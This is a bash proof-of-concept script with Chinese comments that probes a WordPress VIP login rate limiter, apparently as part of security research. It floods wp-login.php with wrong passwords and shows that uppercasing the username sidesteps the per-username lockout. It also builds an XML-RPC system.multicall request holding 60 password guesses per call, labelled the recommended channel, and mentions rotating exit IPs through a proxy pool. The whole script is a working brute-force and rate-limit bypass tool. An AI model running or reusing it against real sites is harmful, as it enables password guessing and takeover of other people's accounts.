#!/usr/bin/env bash
# WordPress VIP：per-username 限速键 = 原始用户名字符串（大小写敏感、不含出口 IP）
#   + wp-login 与 xmlrpc 共用该桶
#   + xmlrpc system.multicall 单请求 60 组同用户名 0 个 429（推荐通道）
# 用法：DOMAIN=example.com ORIGIN=192.0.66.145 XMLHOST=example.com ORIGIN_XML=192.0.66.23 bash poc.sh
set -u
DOMAIN="${DOMAIN:?set DOMAIN}"; ORIGIN="${ORIGIN:?set ORIGIN}"
XMLHOST="${XMLHOST:-$DOMAIN}";   ORIGIN_XML="${ORIGIN_XML:-$ORIGIN}"
UP="${UP:-zz_probe_$(date +%s)}"; PW="${PW:-WrongPw!$$}"
NPW="${NPW:-60}"                 # 单请求内塞多少组错误口令
JAR=$(mktemp); WPL="https://${DOMAIN}/wp-login.php"
CURL=(curl -sk --max-time 30)    # 走记录代理时不要加 --noproxy '*'
hr(){ echo "---------------- $* ----------------"; }

hr "0 通道自检"
"${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -c "$JAR" -b "$JAR" \
  -o /tmp/l.$$ -w 'GET wp-login -> %{http_code} %{size_download}B\n' "$WPL"
grep -o '<title>[^<]*</title>' /tmp/l.$$ || echo '!! 未拿到 WP 登录表单，检查代理/--connect-to/源站 IP'

hr "1 灌满桶（记录第几次出现 login limit）"
i=0
while [ $i -lt 40 ]; do
  i=$((i+1))
  out=$("${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -c "$JAR" -b "$JAR" \
        -o /tmp/p.$$ -w '%{http_code}|%{size_download}' \
        --data-urlencode "log=$UP" --data-urlencode "pwd=$PW" \
        --data 'wp-submit=Log+In&testcookie=1' "$WPL")
  if grep -q 'exceeded the login limit' /tmp/p.$$; then
    echo "  #$i -> $out  [EXCEEDED]"; break
  fi
  echo "  #$i -> $out  incorrect"
  sleep 0.8
done

hr "2 键空间判定：变体首投"
try1(){ "${CURL[@]}" --connect-to "${DOMAIN}:443:${ORIGIN}:443" -c "$JAR" -b "$JAR" \
        -o /tmp/v.$$ -w '%{http_code}|%{size_download}' \
        --data-urlencode "log=$1" --data 'pwd='"$PW"'&wp-submit=Log+In&testcookie=1' "$WPL"
        echo "  log=$1 -> $(cat /tmp/v.$$ | grep -oE 'exceeded the login limit|incorrect' | head -1)"; }
try1 "$(echo "$UP" | tr '[:lower:]' '[:upper:]')"   # 大写 = 新桶 => 绕过
try1 "${UP}_other"                                  # 另一新用户 = 通道正常（对照）
# 换出口（proxy_pool_control rotate）后重投原用户名：仍 exceeded => 键不含 IP

hr "3 跨通道共用桶 + 单请求 ${NPW} 组批量"
build(){ local b='<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>'
  local k=0
  while [ $k -lt "$NPW" ]; do
    b+="<value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><array><data><value><string>${1}</string></value><value><string>bad${k}x</string></value></data></array></value></data></array></value></member></struct></value>"
    k=$((k+1)); done
  printf '%s<data></array></value></param></params></methodCall>' "$b"; }
probe(){ # $1 = 用户名
  build "$1" > /tmp/mc.xml
  "${CURL[@]}" --connect-to "${XMLHOST}:443:${ORIGIN_XML}:443" -H 'Content-Type: text/xml' \
    --data-binary @/tmp/mc.xml -o /tmp/mc.$$ -w '  http=%{http_code} %{size_download}B %{time_total}s' \
    "https://${XMLHOST}/api/xmlrpc.php"
  printf '  user=%s  403=%s  429=%s\n' "$1" \
    "$(grep -c '<int>403</int>' /tmp/mc.$$)" "$(grep -c '<int>429</int>' /tmp/mc.$$)"; }
probe "$UP"                # 通道 1 已打满 => 期望 429（证明共用桶）
probe "${UP}_fresh$RANDOM" # 全新用户 => 期望 403×NPW、0 个 429（无限速）

# 判据：第 2 步大写变体 incorrect => 键为原始字符串可轮转；
#       第 3 步已打满用户 429 + 全新用户 N 条 403/0 条 429 => 跨通道共用桶且 xmlrpc 不限次。
rm -f "$JAR" /tmp/l.$$ /tmp/p.$$ /tmp/v.$$ /tmp/mc.$$ /tmp/mc.xml